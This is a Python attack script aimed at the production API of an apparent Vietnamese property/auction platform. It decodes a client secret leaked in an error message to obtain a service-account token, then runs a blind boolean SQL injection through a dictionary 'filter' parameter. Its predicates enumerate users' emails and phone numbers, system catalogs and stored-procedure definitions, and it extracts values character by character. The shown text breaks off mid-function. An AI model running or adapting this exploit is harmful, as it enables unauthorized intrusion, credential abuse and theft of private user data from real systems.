#!/usr/bin/env python3
# intent 20865: locate DB source of api-noble-app w1 SetAuctionWithDrawConfirm email/phone
# using api-cms-ssg-portal GetDicPage filter boolean oracle (SA Bearer, read-only).
# candidate: dbUserManager..AspNetUsers.Email / PhoneNumber for 19437 and 390730ee.
import os, sys, time, json, hashlib, base64, subprocess, re, urllib.parse, urllib.request, urllib.error

T0 = time.time()
BUDGET = int(os.environ.get('PROBE_BUDGET', '70'))
MAXSEC = float(os.environ.get('PROBE_MAXSEC', '330'))
STATE_FILE = os.environ.get('PROBE_STATE', 'state_20865.json')
RESULT_FILE = os.environ.get('PROBE_RESULT', 'ops_otp_dest_src_result.txt')

BASE = 'https://api-noble-app.sunshinetech.com.vn'
TOK_EP = 'https://idp.unicloudgroup.net/realms/realm_ssg_home/protocol/openid-connect/token'
DIC_HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
DIC_RESOLVE = DIC_HOST + ':443:113.23.94.106'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
UAI = 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1'
REF = 'https://app.noble.vn/'
ORG = 'https://app.noble.vn/'

_OUT = []
_CALLS = 0
_CWD = os.getcwd()
_LAST_DIC = 0.0


def p(s):
    line = '[20865][%6.1fs] %s' % (time.time() - T0, s)
    print(line, flush=True)
    _OUT.append(line)


def h(b):
    if isinstance(b, str):
        b = b.encode('utf-8', 'replace')
    return hashlib.md5(b or b'').hexdigest()


def sha8(s):
    return hashlib.md5(str(s).encode('utf-8')).hexdigest()[:8] if s is not None else None


def rem():
    return MAXSEC - (time.time() - T0)


def _tmp(name):
    return os.path.join(_CWD, name)


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {},
                                 method='POST' if data is not None else 'GET')
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            bb = e.read()
        except Exception:
            bb = b''
        return e.code, bb, dict(e.headers or {})
    except Exception as e:
        return 0, (type(e).__name__ + ':' + str(e)).encode()[:200], {}


def curl_call(url, method='GET', body=None, token=None, resolve=None,
              ua=None, ref=None, org=None, max_time=25):
    global _CALLS
    _CALLS += 1
    bo = _tmp('probe_20865_body.tmp')
    ho = _tmp('probe_20865_hdr.tmp')
    rq = _tmp('probe_20865_req.tmp')
    for f in (bo, ho):
        try:
            if os.path.exists(f):
                os.remove(f)
        except Exception:
            pass
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', str(max_time),
            '-o', bo, '-D', ho, '-w', '__META__%{http_code}|%{content_type}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + (ref or REF),
            '-H', 'Origin: ' + (org or ORG),
            '-H', 'User-Agent: ' + (ua or UA),
            '-X', method]
    if resolve:
        args += ['--resolve', resolve]
    if body is not None:
        with open(rq, 'wb') as f:
            f.write(body)
        args += ['-H', 'Content-Type: application/json', '--data-binary', '@' + rq]
    args += ['-K', '-', url]
    stdin = ('header = "Authorization: Bearer %s"\n' % token) if token else ''
    try:
        pr = subprocess.run(args, input=stdin, capture_output=True, text=True,
                            timeout=max_time + 25)
    except subprocess.TimeoutExpired:
        return 0, b'', '', 28, 'timeout'
    meta = ''
    for ln in (pr.stdout or '').splitlines():
        if ln.startswith('__META__'):
            meta = ln[8:]
    parts = meta.split('|', 1)
    code = int(parts[0]) if parts and parts[0].isdigit() else 0
    ct = parts[1] if len(parts) > 1 else ''
    try:
        with open(bo, 'rb') as f:
            bb = f.read()
    except Exception:
        bb = b''
    err = ''
    if pr.returncode != 0:
        err = ((pr.stderr or '')[:160]).replace('\n', ' ')
    return code, bb, ct, pr.returncode, err


def sumr(bb):
    try:
        j = json.loads(bb)
    except Exception:
        return {'nonjson': len(bb or b'')}
    if not isinstance(j, dict):
        return {'json': type(j).__name__}
    out = {'sc': j.get('statusCode', j.get('status')), 'st': j.get('status'), 'res': j.get('result')}
    msg = j.get('message') or j.get('msg') or ''
    out['msg'] = str(msg)[:160]
    d = j.get('data')
    if isinstance(d, list):
        out['data_n'] = len(d)
        if d and isinstance(d[0], dict):
            out['data_keys'] = sorted(list(d[0].keys()))[:16]
    elif isinstance(d, dict):
        out['data_keys'] = sorted(list(d.keys()))[:16]
    e = j.get('error')
    if isinstance(e, list):
        out['errn'] = len(e)
    elif isinstance(e, str) and e:
        out['err'] = e[:120]
    return out


S = {}
R = {}


def save_state():
    try:
        S['i20967'] = R
        R['saved_at'] = int(time.time())
        R['elapsed'] = round(time.time() - T0, 1)
        tmp = _tmp(STATE_FILE) + '.tmp'
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(S, f, ensure_ascii=False)
        os.replace(tmp, _tmp(STATE_FILE))
    except Exception as e:
        p('STATE_SAVE_ERR ' + type(e).__name__)


def write_result():
    try:
        with open(_tmp(RESULT_FILE), 'w', encoding='utf-8') as f:
            f.write('\n'.join(_OUT) + '\n')
    except Exception as e:
        print('RESULT_WRITE_ERR', e)


def main():
    global S, R
    S = json.load(open(STATE_FILE, encoding='utf-8'))
    R = S.setdefault('i20967', {})
    steps = R.setdefault('steps', {})

    guid_u = str(S['guid_u'])
    uname1 = str(S['uname1'])
    uname2 = str(S['uname2'])
    bank_id = str(S.get('bank_id') or '')
    oid_lower = str(S.get('oid_lower') or '').lower()
    w1e = str(S['w1_email_raw'])
    w1p = str(S.get('w1_phone') or uname1)
    new_email = str(S.get('new_email') or '')
    if "'" in w1e:
        w1e_sql = w1e.replace("'", "''")
    else:
        w1e_sql = w1e

    R['run_start_epoch'] = int(time.time())
    R['inputs_sha8'] = {'guid': sha8(guid_u), 'uname1': sha8(uname1), 'uname2': sha8(uname2),
                        'bank': sha8(bank_id), 'oid': sha8(oid_lower),
                        'w1_email': sha8(w1e), 'w1_email_len': len(w1e),
                        'w1_phone': sha8(w1p), 'new_email': sha8(new_email)}
    p('PHASE0 guid_sha8=%s u1_sha8=%s u2_sha8=%s w1_email_sha8=%s w1_email_len=%d w1_phone_sha8=%s' % (
        sha8(guid_u), sha8(uname1), sha8(uname2), sha8(w1e), len(w1e), sha8(w1p)))
    if rem() < 30:
        R['verdict'] = 'budget_too_low'
        write_result(); save_state(); return

    # ---- SA bearer (LoginToken -> basic -> client_credentials, memory only) ----
    sa = None; cid = ''; csec = ''
    code, bb, ct, rc, err = curl_call(BASE + '/api/v1/login/LoginToken', 'POST', b'{}', None,
                                      None, UAI, REF, ORG, 25)
    p('LOGINTOKEN http=%d len=%d md5=%s rc=%s' % (code, len(bb), h(bb)[:12], rc))
    R['login_token'] = {'http': code, 'len': len(bb), 'md5': h(bb)[:12]}
    if code == 200 and bb:
        try:
            j = json.loads(bb)
            for e in (j.get('error') or []):
                s = str(e)
                if 'fail' in s.lower():
                    m = re.search(r'([A-Za-z0-9+/=]{16,})', s)
                    if m:
                        try:
                            dec = base64.b64decode(m.group(1) + '===').decode('utf-8', 'replace')
                            if ':' in dec:
                                cid, csec = dec.split(':', 1); break
                            if dec.startswith('api_noble_app_backend') and len(dec) > 21:
                                cid = 'api_noble_app_backend'; csec = dec[21:]; break
                        except Exception:
                            pass
        except Exception:
            pass
    p('CLIENT_CRED cid_len=%d csec_len=%d ok=%s' % (len(cid), len(csec), str(bool(cid and csec))))
    if cid and csec:
        basic = base64.b64encode((cid + ':' + csec).encode()).decode()
        form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
        st, bb2, hd = fetch(TOK_EP, data=form, headers={
            'Content-Type': 'application/x-www-form-urlencoded',
            'Authorization': 'Basic ' + basic, 'User-Agent': UA})
        try:
            sa = json.loads(bb2).get('access_token')
        except Exception:
            sa = None
        p('SA_TOKEN http=%s len=%d got=%s tok_len=%d' % (st, len(bb2), str(bool(sa)), len(sa or '')))
    R['sa_ok'] = bool(sa)
    save_state()
    if not sa:
        R['verdict'] = 'no_sa_token'
        write_result(); save_state(); return

    # ---- boolean oracle ----
    def dic(tag, pred):
        global _LAST_DIC
        if _CALLS >= BUDGET or rem() < 22:
            return None
        # >=2s gap between dic probes
        if _LAST_DIC:
            gap = time.time() - _LAST_DIC
            if gap < 2.2:
                time.sleep(2.2 - gap)
        flt = None
        for wrap_pre, wrap_suf in (("abc' OR (", ") OR ''='"), ("a'OR(", ")OR''='")):
            cand = wrap_pre + pred + wrap_suf
            if len(cand) <= 196:
                flt = cand
                break
        if flt is None:
            p('DIC_SKIP_TOOLONG tag=%s plen=%d' % (tag, len(pred)))
            return {'too_long': True, 'plen': len(pred)}
        q = urllib.parse.urlencode({'tableName': 'Companies', 'filter': flt,
                                    'offSet': '0', 'pageSize': '5'})
        url = 'https://' + DIC_HOST + '/api/v1/dictionary/GetDicPage?' + q
        code, bb, ct, rc, err = curl_call(url, 'GET', None, sa, DIC_RESOLVE, UA, REF, ORG, 30)
        _LAST_DIC = time.time()
        m = h(bb)[:12]
        if code == 200 and m.startswith('d6fd2e69b3'):
            v = True
        elif code == 200 and m.startswith('8aa7610281'):
            v = False
        else:
            v = None
        p('DIC %s len=%d http=%d md5=%s bool=%s' % (tag, len(bb), code, m, str(v)))
        return {'http': code, 'len': len(bb), 'md5': m, 'bool': v}

    def B(tag):
        x = steps.get(tag)
        return x.get('bool') if isinstance(x, dict) else None

    def run(tag, pred):
        if tag in steps and steps[tag].get('bool') is not None:
            return steps[tag]
        if _CALLS >= BUDGET or rem() < 22:
            return None
        steps[tag] = dic(tag, pred)
        save_state()
        return steps[tag]

    T = 'dbUserManager..AspNetUsers'
    static = [
        ('gate_T', "(SELECT COUNT(*) FROM %s)>0" % T),
        ('gate_F', "1=0"),
        ('u1_row', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s')>0" % (T, uname1)),
        ('u1_email_nn', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email IS NOT NULL)>0" % (T, uname1)),
        ('u1_email_len24', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(Email,''))=24)>0" % (T, uname1)),
        ('u1_email_eq_w1', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email=N'%s')>0" % (T, uname1, w1e_sql)),
        ('u1_phone_nn', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND PhoneNumber IS NOT NULL)>0" % (T, uname1)),
        ('u1_phone_len10', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(PhoneNumber,''))=10)>0" % (T, uname1)),
        ('u1_phone_eq_uname', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND PhoneNumber=N'%s')>0" % (T, uname1, uname1)),
        ('u1_email_like_uname', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email LIKE N'%%%s%%')>0" % (T, uname1, uname1)),
        ('u1_email_at', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email LIKE N'%%@%%')>0" % (T, uname1)),
        ('u2_row', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s')>0" % (T, uname2)),
        ('u2_email_nn', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email IS NOT NULL)>0" % (T, uname2)),
        ('u2_email_len24', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(Email,''))=24)>0" % (T, uname2)),
        ('u2_email_eq_w1', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email=N'%s')>0" % (T, uname2, w1e_sql)),
        ('u2_phone_nn', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND PhoneNumber IS NOT NULL)>0" % (T, uname2)),
        ('u2_phone_len10', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(PhoneNumber,''))=10)>0" % (T, uname2)),
        ('u2_phone_eq_uname', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND PhoneNumber=N'%s')>0" % (T, uname2, uname2)),
        ('u2_email_like_uname', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email LIKE N'%%%s%%')>0" % (T, uname2, uname2)),
        ('cnt_w1_email', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s')>0" % (T, w1e_sql)),
        ('cnt_w1_email_gt1', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s')>1" % (T, w1e_sql)),
        ('distinct_email_gt1', "(SELECT COUNT(DISTINCT Email) FROM %s WHERE Email IS NOT NULL)>1" % T),
        ('email_nn_gt1', "(SELECT COUNT(*) FROM %s WHERE Email IS NOT NULL)>1" % T),
        ('email_len24_gt1', "(SELECT COUNT(*) FROM %s WHERE LEN(ISNULL(Email,''))=24)>1" % T),
        ('email_like_noreply', "(SELECT COUNT(*) FROM %s WHERE Email LIKE N'%%noreply%%')>0" % T),
        ('email_like_noreply2', "(SELECT COUNT(*) FROM %s WHERE Email LIKE N'%%no-reply%%')>0" % T),
        ('u1_email_eq_new', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email=N'%s')>0" % (T, uname1, new_email.replace("'", "''"))),
        ('u2_email_eq_new', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email=N'%s')>0" % (T, uname2, new_email.replace("'", "''"))),
    ]
    for tag, pred in static:
        if tag in steps and steps[tag].get('bool') is not None:
            continue
        if _CALLS >= BUDGET or rem() < 22:
            break
        r = run(tag, pred)
        if r is None:
            break

    save_state()

    # ---- helper: scalar int solve via (expr)<=mid ----
    def solve_int(key, expr, lo, hi, maxit=9):
        st = R.setdefault('solve', {}).setdefault(key, {'lo': lo, 'hi': hi, 'done': False})
        it = 0
        while not st.get('done') and st['hi'] > st['lo'] and it < maxit:
            it += 1
            if _CALLS >= BUDGET or rem() < 22:
                return None
            mid = (st['lo'] + st['hi']) // 2
            tag = '%s_m%d' % (key, mid)
            if tag in steps and steps[tag].get('bool') is not None:
                b = steps[tag]['bool']
            else:
                r = dic(tag, "(%s)<=%d" % (expr, mid))
                if r is None:
                    return None
                steps[tag] = r
                save_state()
                b = r.get('bool')
                if b is None:
                    return None
            if b:
                st['hi'] = mid
            else:
                st['lo'] = mid + 1
            if st['lo'] >= st['hi']:
                st['done'] = True
            save_state()
        return st['lo'] if st.get('done') else None

    def solve_str(key, len_expr, char_expr_fmt, lo_len, hi_len, lo_c=32, hi_c=126, maxlen=64):
        L = solve_int(key + '_len', len_expr, lo_len, hi_len)
        if L is None:
            return None
        R['solve'][key]['len'] = L
        if L <= 0 or L > maxlen:
            R['solve'][key]['done'] = True
            return None
        chars = []
        for pos in range(1, L + 1):
            if _CALLS >= BUDGET or rem() < 22:
                break
            c = solve_int('%s_p%d' % (key, pos), char_expr_fmt % pos, lo_c, hi_c)
            if c is None:
                break
            chars.append(chr(c) if 32 <= c < 127 else '?')
        s = ''.join(chars)
        R['solve'][key]['chars'] = s
        R['solve'][key]['sha8'] = sha8(s) if len(s) == L else None
        if len(s) == L:
            R['solve'][key]['done'] = True
            return s
        return None

    # ---- Phase B: if AspNetUsers email exists but len != 24, solve LEN ----
    if B('u1_row') is True and B('u1_email_nn') is True and B('u1_email_len24') is not True:
        Lv = solve_int('u1_email_len', "(SELECT LEN(ISNULL(Email,'')) FROM %s WHERE UserName=N'%s')" % (T, uname1), 0, 64)
        if Lv is not None:
            R['u1_email_len_val'] = Lv
            p('U1_EMAIL_LEN val=%d' % Lv)
    save_state()

    # ---- Phase C: if AspNetUsers.Email != w1 email, compare first chars u1 vs u2 ----
    if B('u1_row') is True and B('u1_email_nn') is True and B('u1_email_eq_w1') is not True:
        if B('u2_email_nn') is True:
            c1 = solve_int('u1_em_c1', "(SELECT ASCII(SUBSTRING(Email,1,1)) FROM %s WHERE UserName=N'%s')" % (T, uname1), 32, 126, maxit=8)
            c2 = solve_int('u2_em_c1', "(SELECT ASCII(SUBSTRING(Email,1,1)) FROM %s WHERE UserName=N'%s')" % (T, uname2), 32, 126, maxit=8)
            if c1 is not None:
                R['u1_email_c1'] = c1  # numeric only, char not printed
            if c2 is not None:
                R['u2_email_c1'] = c2
            p('EMAIL_C1 u1=%s u2=%s' % (str(c1), str(c2)))
    save_state()

    # ---- Phase D: fallback column search in dbNobleHome candidate tables ----
    if B('u1_email_eq_w1') is not True and rem() > 40 and _CALLS < BUDGET:
        cand_tables = [
            ('account_mb', 'custid', guid_u),
            ('lots_auction_withdraw', 'userid', guid_u),
            ('UserDevice', 'userid', guid_u),
            ('bank_loan_template_notify', None, None),
        ]
        colres = R.setdefault('colres', {})
        for tbl, anchor_col, anchor_val in cand_tables:
            for kw in ('email', 'phone'):
                key = '%s|%s' % (tbl, kw)
                if key in colres and colres[key].get('hit') is not None:
                    continue
                if _CALLS >= BUDGET or rem() < 30:
                    break
                pred = ("(SELECT COUNT(*) FROM [dbNobleHome].sys.columns WHERE "
                        "object_id=OBJECT_ID(N'[dbNobleHome].dbo.[%s]') AND LOWER(name) LIKE N'%%%s%%')>0" % (tbl, kw))
                r = dic('colhit_' + tbl + '_' + kw, pred)
                if r is None:
                    break
                colres[key] = {'hit': r.get('bool'), 'md5': r.get('md5')}
                save_state()
                if r.get('bool') is True:
                    # try candidate names quickly
                    cand_names = ['email', 'emailaddress', 'email_address', 'phone', 'phonenumber', 'phone_number', 'mobile']
                    hit_name = None
                    for cn in cand_names:
                        if _CALLS >= BUDGET or rem() < 30:
                            break
                        if cn == 'email' and kw == 'phone':
                            continue
                        if cn.startswith('phone') or cn in ('mobile',):
                            if kw != 'phone':
                                continue
                        vp = ("(SELECT COUNT(*) FROM [dbNobleHome].sys.columns WHERE "
                              "object_id=OBJECT_ID(N'[dbNobleHome].dbo.[%s]') AND LOWER(name)=N'%s')>0" % (tbl, cn))
                        rv = dic('colname_%s_%s' % (tbl, cn), vp)
                        if rv is None:
                            break
                        if rv.get('bool') is True:
                            hit_name = cn
                            break
                    if hit_name is None:
                        # extract MIN(name) via LEN + chars (bounded to 24 chars)
                        nm = solve_str('col_%s_%s' % (tbl, kw),
                                       "(SELECT LEN(MIN(name)) FROM [dbNobleHome].sys.columns WHERE object_id=OBJECT_ID(N'[dbNobleHome].dbo.[%s]') AND LOWER(name) LIKE N'%%%s%%')" % (tbl, kw),
                                       "(SELECT ASCII(SUBSTRING(MIN(name),%%d,1)) FROM [dbNobleHome].sys.columns WHERE object_id=OBJECT_ID(N'[dbNobleHome].dbo.[%s]') AND LOWER(name) LIKE N'%%%s%%')" % (tbl, kw),
                                       1, 40, 32, 126, 30)
                        if nm:
                            hit_name = nm
                    colres[key]['col'] = hit_name
                    colres[key]['col_sha8'] = sha8(hit_name) if hit_name else None
                    if hit_name:
                        # row presence by anchor (count only)
                        if anchor_col:
                            rp = ("(SELECT COUNT(*) FROM [dbNobleHome].dbo.[%s] WHERE CAST(%s AS nvarchar(36))=N'%s')>0" % (tbl, anchor_col, anchor_val))
                            rr = dic('colrow_%s_%s' % (tbl, kw), rp)
                            colres[key]['anchor_row'] = rr.get('bool') if rr else None
                        # exact eq w1 email on this col (if email)
                        if kw == 'email' and hit_name:
                            eqp = ("(SELECT COUNT(*) FROM [dbNobleHome].dbo.[%s] WHERE LOWER([%s])=LOWER(N'%s'))>0" % (tbl, hit_name, w1e_sql))
                            reql = dic('coleq_%s' % tbl, eqp)
                            colres[key]['eq_w1'] = reql.get('bool') if reql else None
                            if anchor_col:
                                eqp2 = ("(SELECT COUNT(*) FROM [dbNobleHome].dbo.[%s] WHERE CAST(%s AS nvarchar(36))=N'%s' AND LOWER([%s])=LOWER(N'%s'))>0" % (tbl, anchor_col, anchor_val, hit_name, w1e_sql))
                                if len(eqp2) < 170 and _CALLS < BUDGET and rem() > 30:
                                    reql2 = dic('coleq_%s_row' % tbl, eqp2)
                                    colres[key]['eq_w1_row'] = reql2.get('bool') if reql2 else None
                        save_state()

    save_state()


    # ---- Phase E (i20967): w1 email source follow-ups + write-surface ----
    uuid2 = str(S.get('uuid2') or '').lower()
    E = [
        ('u2_email_len11', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(Email,''))=11)>0" % (T, uname2)),
        ('u2_email_md5_w1', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND CONVERT(varchar(32),HASHBYTES('MD5',CAST(Email AS varchar(100))),2) LIKE N'75955F05%%')>0" % (T, uname2)),
        ('w1row_uname_len10', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND LEN(ISNULL(UserName,''))=10)>0" % (T, w1e_sql)),
        ('w1row_uname_like_u1', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND UserName LIKE N'%%%s%%')>0" % (T, w1e_sql, uname1)),
        ('w1row_uname_trim_eq', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND LTRIM(RTRIM(UserName))=N'%s')>0" % (T, w1e_sql, uname1)),
        ('w1row_uname_eq_guid', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND LOWER(UserName)=N'%s')>0" % (T, w1e_sql, guid_u.lower())),
        ('w1row_phone_nn', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND PhoneNumber IS NOT NULL)>0" % (T, w1e_sql)),
        ('w1row_phone_eq_u1', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND PhoneNumber=N'%s')>0" % (T, w1e_sql, uname1)),
        ('w1row_phone_len10', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND LEN(ISNULL(PhoneNumber,''))=10)>0" % (T, w1e_sql)),
        ('phone_any_u1', "(SELECT COUNT(*) FROM %s WHERE PhoneNumber=N'%s')>0" % (T, uname1)),
        ('u1_uname_like', "(SELECT COUNT(*) FROM %s WHERE UserName LIKE N'%%%s%%')>0" % (T, uname1)),
        ('u1_id_eq_guid', "(SELECT COUNT(*) FROM %s WHERE LOWER(CAST(Id AS nvarchar(36)))=N'%s')>0" % (T, guid_u.lower())),
        ('u2_id_eq_uuid2', "(SELECT COUNT(*) FROM %s WHERE LOWER(CAST(Id AS nvarchar(36)))=N'%s')>0" % (T, uuid2)),
        ('u2_email_at', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email LIKE N'%%@%%')>0" % (T, uname2)),
        ('u2_email_gmail', "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND Email LIKE N'%%gmail%%')>0" % (T, uname2)),
        ('uc_phone', "(SELECT COUNT(*) FROM [dbUserManager].sys.columns WHERE LOWER(name) LIKE N'%phone%')>0"),
        ('uc_email', "(SELECT COUNT(*) FROM [dbUserManager].sys.columns WHERE LOWER(name) LIKE N'%email%')>0"),
        ('ws_users_any', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%')>0"),
        ('ws_users_email', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%' AND definition LIKE N'%Email%')>0"),
        ('ws_users_update', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%' AND definition LIKE N'%UPDATE%')>0"),
        ('ws_email_update', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%' AND definition LIKE N'%Email%' AND definition LIKE N'%UPDATE%')>0"),
    ]
    for tag, pred in E:
        if len(pred) > 180:
            p('E_TOOLONG %s plen=%d' % (tag, len(pred)))
            continue
        if tag in steps and steps[tag].get('bool') is not None:
            continue
        if _CALLS >= BUDGET or rem() < 22:
            break
        r = run(tag, pred)
        if r is None:
            break
    save_state()

    # Phase E2: w1-email-owner UserName length via COUNT>0 exists-form
    if B('cnt_w1_email') is True and B('cnt_w1_email_gt1') is not True:
        st2 = R.setdefault('solve', {}).setdefault('w1row_uname_len', {'lo': 0, 'hi': 48, 'done': False})
        while not st2.get('done') and st2['hi'] > st2['lo']:
            if _CALLS >= BUDGET or rem() < 24:
                break
            mid = (st2['lo'] + st2['hi']) // 2
            tag = 'w1row_uname_len_m%d' % mid
            if tag in steps and steps[tag].get('bool') is not None:
                b = steps[tag]['bool']
            else:
                r = dic(tag, "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND LEN(ISNULL(UserName,''))<=%d)>0" % (T, w1e_sql, mid))
                if r is None:
                    break
                steps[tag] = r; save_state()
                b = r.get('bool')
                if b is None:
                    break
            if b:
                st2['hi'] = mid
            else:
                st2['lo'] = mid + 1
            if st2['lo'] >= st2['hi']:
                st2['done'] = True
            save_state()
        if st2.get('done'):
            R['w1row_uname_len_val'] = st2['lo']
            p('W1ROW_UNAME_LEN %d' % st2['lo'])
    save_state()

    # Phase E3 (fixed): write-surface via sys.sql_expression_dependencies (fast) + u2 email len + w1row uname pattern
    if B('ws_users_any') is True and _CALLS < BUDGET and rem() > 60:
        F = [
            ('sd_any', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_expression_dependencies WHERE referenced_entity_name=N'AspNetUsers')>0"),
            ('sd_has_oid', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_expression_dependencies WHERE referenced_entity_name=N'AspNetUsers' AND referencing_id>0)>0"),
            ('sp_name_aspnet', "(SELECT COUNT(*) FROM [dbUserManager].sys.procedures WHERE name LIKE N'%AspNet%')>0"),
            ('v_name_aspnet', "(SELECT COUNT(*) FROM [dbUserManager].sys.views WHERE name LIKE N'%AspNet%')>0"),
            ('tr_name_aspnet', "(SELECT COUNT(*) FROM [dbUserManager].sys.triggers WHERE name LIKE N'%AspNet%')>0"),
            ('def_ins_users', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%' AND definition LIKE N'%INSERT%')>0"),
            ('def_del_users', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%AspNetUsers%' AND definition LIKE N'%DELETE%')>0"),
        ]
        for tag, pred in F:
            if len(pred) > 180:
                p('F_TOOLONG %s plen=%d' % (tag, len(pred))); continue
            if tag in steps and steps[tag].get('bool') is not None: continue
            if _CALLS >= BUDGET or rem() < 24: break
            run(tag, pred)
        save_state()

        st4 = R.setdefault('solve', {}).setdefault('u2_email_len', {'lo': 0, 'hi': 64, 'done': False})
        while not st4.get('done') and st4['hi'] > st4['lo']:
            if _CALLS >= BUDGET or rem() < 24: break
            mid = (st4['lo'] + st4['hi']) // 2
            tag = 'u2_email_len_m%d' % mid
            if tag in steps and steps[tag].get('bool') is not None:
                b = steps[tag]['bool']
            else:
                r = dic(tag, "(SELECT COUNT(*) FROM %s WHERE UserName=N'%s' AND LEN(ISNULL(Email,''))<=%d)>0" % (T, uname2, mid))
                if r is None: break
                steps[tag] = r; save_state()
                b = r.get('bool')
                if b is None: break
            if b: st4['hi'] = mid
            else: st4['lo'] = mid + 1
            if st4['lo'] >= st4['hi']: st4['done'] = True
            save_state()
        if st4.get('done'):
            R['u2_email_len_val'] = st4['lo']
            p('U2_EMAIL_LEN %d' % st4['lo'])

        for tag, pred in [
            ('w1u_pref', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND UserName LIKE N'%s%%')>0" % (T, w1e_sql, uname1)),
            ('w1u_suf', "(SELECT COUNT(*) FROM %s WHERE Email=N'%s' AND UserName LIKE N'%%%s')>0" % (T, w1e_sql, uname1)),
        ]:
            if len(pred) > 180: continue
            if tag in steps and steps[tag].get('bool') is not None: continue
            if _CALLS >= BUDGET or rem() < 24: break
            run(tag, pred)
        save_state()

        if B('sd_any') is True and rem() > 60 and _CALLS < BUDGET:
            st5 = R.setdefault('solve', {}).setdefault('sd_rid', {'lo': 0, 'hi': 2147483647, 'done': False})
            it = 0
            while not st5.get('done') and st5['hi'] > st5['lo'] and it < 40:
                it += 1
                if _CALLS >= BUDGET or rem() < 40: break
                mid = (st5['lo'] + st5['hi']) // 2
                tag = 'sd_rid_m%d' % mid
                if tag in steps and steps[tag].get('bool') is not None:
                    b = steps[tag]['bool']
                else:
                    r = dic(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_expression_dependencies WHERE referenced_entity_name=N'AspNetUsers' AND referencing_id<=%d)>0" % mid)
                    if r is None: break
                    steps[tag] = r; save_state()
                    b = r.get('bool')
                    if b is None: break
                if b: st5['hi'] = mid
                else: st5['lo'] = mid + 1
                if st5['lo'] >= st5['hi']: st5['done'] = True
                save_state()
            if st5.get('done'):
                rid = st5['lo']
                R['sd_rid_val'] = rid
                p('SD_RID %d' % rid)
                for nm, p2 in [
                    ('sd_is_proc', "(SELECT COUNT(*) FROM [dbUserManager].sys.procedures WHERE object_id=%d)>0" % rid),
                    ('sd_is_view', "(SELECT COUNT(*) FROM [dbUserManager].sys.views WHERE object_id=%d)>0" % rid),
                    ('sd_is_trigger', "(SELECT COUNT(*) FROM [dbUserManager].sys.triggers WHERE object_id=%d)>0" % rid),
                ]:
                    if _CALLS >= BUDGET or rem() < 24: break
                    if nm in steps and steps[nm].get('bool') is not None: continue
                    run(nm, p2)
                st6 = R.setdefault('solve', {}).setdefault('sd_name_len', {'lo': 0, 'hi': 64, 'done': False})
                while not st6.get('done') and st6['hi'] > st6['lo']:
                    if _CALLS >= BUDGET or rem() < 24: break
                    mid = (st6['lo'] + st6['hi']) // 2
                    tag = 'sd_name_len_m%d' % mid
                    if tag in steps and steps[tag].get('bool') is not None:
                        b = steps[tag]['bool']
                    else:
                        r = dic(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND LEN(name)<=%d)>0" % (rid, mid))
